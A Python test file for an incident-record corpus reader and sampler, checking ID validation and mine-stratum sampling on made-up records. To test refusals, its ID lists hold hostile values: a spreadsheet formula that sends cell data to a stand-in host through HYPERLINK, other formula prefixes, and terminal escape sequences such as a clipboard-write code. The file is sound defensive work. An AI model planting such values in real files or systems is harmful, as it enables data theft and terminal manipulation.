# Copyright 2026 Copenhagen Hazard Mapping and GeoLambda GmbH
# SPDX-License-Identifier: Apache-2.0

"""The incident records and the sample (P5b, group 2). Made-up records only."""

import csv
import io
import logging
import sys
import unicodedata
from pathlib import Path

import pytest
from extraction_fixture import extraction_rules, record, write_corpus

from landrelease_llm.extraction.corpus import Record, draw_sample, has_control, mine_stratum, read_corpus
from landrelease_llm.extraction.outputs import COLUMNS, csv_row, write_extraction_csv
from landrelease_llm.extraction.problems import RunRefused


def test_a_record_keeps_the_description_apart_from_the_reference_fields(tmp_path: Path) -> None:
    feature = record("e-1", "Made-up text.", explosiveWeapon1="Thing", admin1="North", notAReferenceField="x")
    records = read_corpus(write_corpus(tmp_path / "c.geojson", [feature]), extraction_rules())
    assert records[0].event_id == "e-1"
    assert records[0].description == "Made-up text."
    assert records[0].point == (2.5, 2.5)
    assert records[0].reference["explosiveWeapon1"] == "Thing"
    assert records[0].reference["admin1"] == "North"
    assert "notAReferenceField" not in records[0].reference
    assert "eventDescription" not in records[0].reference
    assert "event_id" not in records[0].reference


def test_a_numeric_id_becomes_text(tmp_path: Path) -> None:
    records = read_corpus(write_corpus(tmp_path / "c.geojson", [record(17)]), extraction_rules())
    assert records[0].event_id == "17"


def test_a_missing_id_refuses_the_file_with_a_count_and_no_text(tmp_path: Path) -> None:
    features = [record("e-1"), record(None, "Secret made-up text."), record("  ")]
    with pytest.raises(RunRefused, match="id_missing: event_id: 2 record") as caught:
        read_corpus(write_corpus(tmp_path / "c.geojson", features), extraction_rules())
    assert "Secret" not in str(caught.value)


UNSAFE_IDS = ['=HYPERLINK("https://example.invalid/?d="&B2,"x")', "+1", "@SUM(1)", "-1+1", "-", "-x", "-1.5", "\t=1"]


@pytest.mark.parametrize("unsafe", UNSAFE_IDS)
def test_an_id_a_spreadsheet_reads_as_a_formula_refuses_the_file_with_a_count_and_no_text(
    tmp_path: Path, unsafe: str
) -> None:
    """M-28 (Phase 10d): the ID is the first column of `extraction.csv`, which is written unescaped."""
    features = [record("e-1"), record(unsafe, "Secret made-up text.")]
    with pytest.raises(RunRefused, match="id_unsafe: event_id: 1 record") as caught:
        read_corpus(write_corpus(tmp_path / "c.geojson", features), extraction_rules())
    assert unsafe.strip() not in str(caught.value) and "Secret" not in str(caught.value)


def test_unsafe_ids_are_counted_together_with_missing_ones(tmp_path: Path) -> None:
    features = [record("=1"), record("+2"), record(None), record("e-1")]
    with pytest.raises(RunRefused) as caught:
        read_corpus(write_corpus(tmp_path / "c.geojson", features), extraction_rules())
    assert "id_missing: event_id: 1 record" in str(caught.value)
    assert "id_unsafe: event_id: 2 record" in str(caught.value)


ACCEPTED_IDS = ["-12", -7, 17, "e-1", "A@1", "x=1", "12-3"]


def test_ordinary_ids_and_negative_whole_numbers_are_accepted(tmp_path: Path) -> None:
    features = [record(value) for value in ACCEPTED_IDS]
    records = read_corpus(write_corpus(tmp_path / "c.geojson", features), extraction_rules())
    assert [r.event_id for r in records] == ["-12", "-7", "17", "e-1", "A@1", "x=1", "12-3"]


def test_an_accepted_corpus_still_gives_a_byte_identical_extraction_csv(tmp_path: Path) -> None:
    """M-28: the fix refuses at reading; `extraction.csv` stays the plain writer's output, the IDs as read."""
    ids = ["-12", "17", "e-1", "A@1", "x=1"]
    records = read_corpus(write_corpus(tmp_path / "c.geojson", [record(i) for i in ids]), extraction_rules())
    lines = [
        {
            "event_id": r.event_id,
            "run_id": "20261112T000000Z-0000000",
            "status": "extracted",
            "fields": {},
            "place": {"status": "unresolved", "reason": None},
            "event_class": None,
            "event_class_confidence": None,
        }
        for r in records
    ]
    workbooks, source = {"tree": "0" * 64}, "made-up source"
    path = tmp_path / "extraction.csv"
    write_extraction_csv(path, lines, workbooks, source)
    plain = io.StringIO(newline="")
    writer = csv.DictWriter(plain, fieldnames=COLUMNS)
    writer.writeheader()
    for line in lines:
        writer.writerow(csv_row(line, workbooks, source))
    assert path.read_bytes() == plain.getvalue().encode("utf-8")
    with path.open(encoding="utf-8", newline="") as handle:
        assert [row["event_id"] for row in csv.DictReader(handle)] == ids


CONTROL_IDS = ["12\x1b]52;c;eA==\x07", "12\x1b[2J", "e\x00-1", "e-1\x7f", "e\x9b2J", "e\x851", "e\n1", "e\t1"]


@pytest.mark.parametrize("hostile", CONTROL_IDS)
def test_an_id_with_a_control_character_refuses_the_file_with_a_count_and_no_text(tmp_path: Path, hostile: str) -> None:
    """M-29 (Phase 10e): C0, DEL and C1 - ESC, BEL, CSI, a line break inside the ID - never reach a log or an output."""
    features = [record("e-2"), record(hostile, "Secret made-up text.")]
    with pytest.raises(RunRefused, match="id_control: event_id: 1 record") as caught:
        read_corpus(write_corpus(tmp_path / "c.geojson", features), extraction_rules())
    assert hostile not in str(caught.value) and "Secret" not in str(caught.value)
    assert not any(char in str(caught.value) for char in "\x1b\x07\x00\x7f\x9b\x85")


def test_control_unsafe_and_missing_ids_are_counted_together(tmp_path: Path) -> None:
    features = [record("e\x1b1"), record("e\x072"), record("=1"), record(None), record("e-1")]
    with pytest.raises(RunRefused) as caught:
        read_corpus(write_corpus(tmp_path / "c.geojson", features), extraction_rules())
    for line in ("id_missing: event_id: 1 record", "id_unsafe: event_id: 1 record", "id_control: event_id: 2 record"):
        assert line in str(caught.value)


def test_the_control_check_refuses_exactly_the_unicode_control_characters() -> None:
    """M-29: over every code point, an ID is refused for a character only when Unicode files it as control (Cc):
    U+0000-001F, U+007F-009F. Every script, a no-break space, a zero-width joiner and a bidi mark are accepted here
    (the log escapes the unprintable ones)."""
    refused = [c for c in map(chr, range(sys.maxunicode + 1)) if has_control(f"a{c}b")]
    assert refused == [c for c in map(chr, range(sys.maxunicode + 1)) if unicodedata.category(c) == "Cc"]
    assert [ord(c) for c in refused] == [*range(0x20), *range(0x7F, 0xA0)]


# no-break space, zero-width joiner, bidi override, an Arabic and a Devanagari letter, soft hyphen; synthetic
NON_CONTROL_IDS = [
    f"e{chr(0x00A0)}1",
    f"e{chr(0x200D)}1",
    f"e{chr(0x202E)}1",
    f"{chr(0x0628)}-1",
    f"{chr(0x0928)}-2",
    f"e{chr(0x00AD)}3",
]


def test_ids_without_a_control_character_are_accepted_whatever_their_script(tmp_path: Path) -> None:
    features = [record(i) for i in NON_CONTROL_IDS]
    records = read_corpus(write_corpus(tmp_path / "c.geojson", features), extraction_rules())
    assert [r.event_id for r in records] == NON_CONTROL_IDS


def test_a_repeated_id_refuses_the_file(tmp_path: Path) -> None:
    features = [record("e-1"), record("e-1"), record("e-2"), record("e-2"), record("e-3")]
    with pytest.raises(RunRefused, match="id_repeated: event_id: 2 value"):
        read_corpus(write_corpus(tmp_path / "c.geojson", features), extraction_rules())


def _records(count: int, **reference: object) -> list[Record]:
    return [Record(f"r-{n:03d}", "", dict(reference), None) for n in range(count)]


def test_the_mine_stratum_takes_each_of_its_three_conditions() -> None:
    records = [
        Record("a", "", {"launchMethod": "Mine"}, None),
        Record("b", "", {"activationMethod": "Victim-activated"}, None),
        Record("c", "", {"unexploded": "an old shell"}, None),
        Record("d", "", {"launchMethod": "Air", "activationMethod": "Unclear", "unexploded": None}, None),
        Record("e", "", {"unexploded": ""}, None),
    ]
    assert mine_stratum(records, extraction_rules()) == ["a", "b", "c"]


def _sample_rules(size: int, random_min: int, expected: int) -> dict:
    rules = extraction_rules()
    rules["sample"] = {**rules["sample"], "size": size, "random_min": random_min, "expected_mine_stratum": expected}
    return rules


def test_the_sample_is_the_whole_mine_stratum_and_the_rest_drawn_at_random() -> None:
    records = _records(3, launchMethod="Mine") + [Record(f"x-{n:03d}", "", {}, None) for n in range(40)]
    sample = draw_sample(records, _sample_rules(size=10, random_min=4, expected=3))
    assert sample.mine == ("r-000", "r-001", "r-002")
    assert len(sample.random) == 7
    assert not set(sample.mine) & set(sample.random)
    assert all(event_id.startswith("x-") for event_id in sample.random)
    assert list(sample.random) == sorted(sample.random)


def test_a_large_mine_stratum_still_gets_random_min_records_at_random() -> None:
    records = _records(8, launchMethod="Mine") + [Record(f"x-{n:03d}", "", {}, None) for n in range(40)]
    sample = draw_sample(records, _sample_rules(size=10, random_min=4, expected=8))
    assert (len(sample.mine), len(sample.random)) == (8, 4)


def test_the_same_seed_and_records_give_the_same_ids_and_another_seed_others() -> None:
    records = [Record(f"x-{n:03d}", "", {}, None) for n in range(200)]
    rules = _sample_rules(size=20, random_min=5, expected=0)
    first, second = draw_sample(records, rules), draw_sample(list(reversed(records)), rules)
    assert first == second
    rules["sample"]["seed"] += 1
    assert draw_sample(records, rules).random != first.random


def test_a_mine_stratum_of_another_size_than_expected_is_logged(caplog: pytest.LogCaptureFixture) -> None:
    records = _records(2, launchMethod="Mine")
    with caplog.at_level(logging.WARNING, "landrelease_llm.extraction.corpus"):
        draw_sample(records, _sample_rules(size=10, random_min=4, expected=7))
    assert "mine stratum: 2 records, expected 7" in caplog.text


def test_the_rules_mine_stratum_and_sample_size() -> None:
    """The sample size from the tracked rules; the mine stratum and its expected size from the synthetic private rules
    (M-12)."""
    sample = extraction_rules()["sample"]
    assert (sample["size"], sample["random_min"], sample["expected_mine_stratum"]) == (500, 250, 3)
    assert sample["mine_stratum"] == [
        {"field": "launchMethod", "equals": "Mine"},
        {"field": "activationMethod", "equals": "Victim-activated"},
        {"field": "unexploded", "filled": True},
    ]
